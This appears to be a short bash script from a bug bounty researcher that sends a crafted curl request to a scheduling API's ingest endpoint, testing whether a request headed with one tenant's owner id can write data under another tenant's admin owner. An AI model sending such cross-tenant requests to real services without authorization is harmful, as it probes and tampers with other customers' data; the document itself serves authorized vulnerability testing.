#!/bin/bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
echo "[$(date -u +%H:%M:%S)] R1 INGEST cross-tenant: hdr X-Secondo-Owner: aa5388e2 (T1 careers) but body owner=d25a5c1a (T2 admin), arbitrary event_name + extra fields"
curl -4 -sS -o r1_body.txt -w "status=%{http_code} bytes=%{size_download} time=%{time_total}\n" \
  -A "$UA" -H "X-Bug-Bounty: HackerOne-whocallme" \
  -H "Content-Type: application/json" -H "X-Secondo-Owner: aa5388e2" \
  -H "Origin: https://careers.acuityscheduling.com" -H "Referer: https://careers.acuityscheduling.com/schedule/aa5388e2" \
  --data-binary @r1.json "https://careers.acuityscheduling.com/api/scheduling/v1/ingest"
cat r1_body.txt; echo
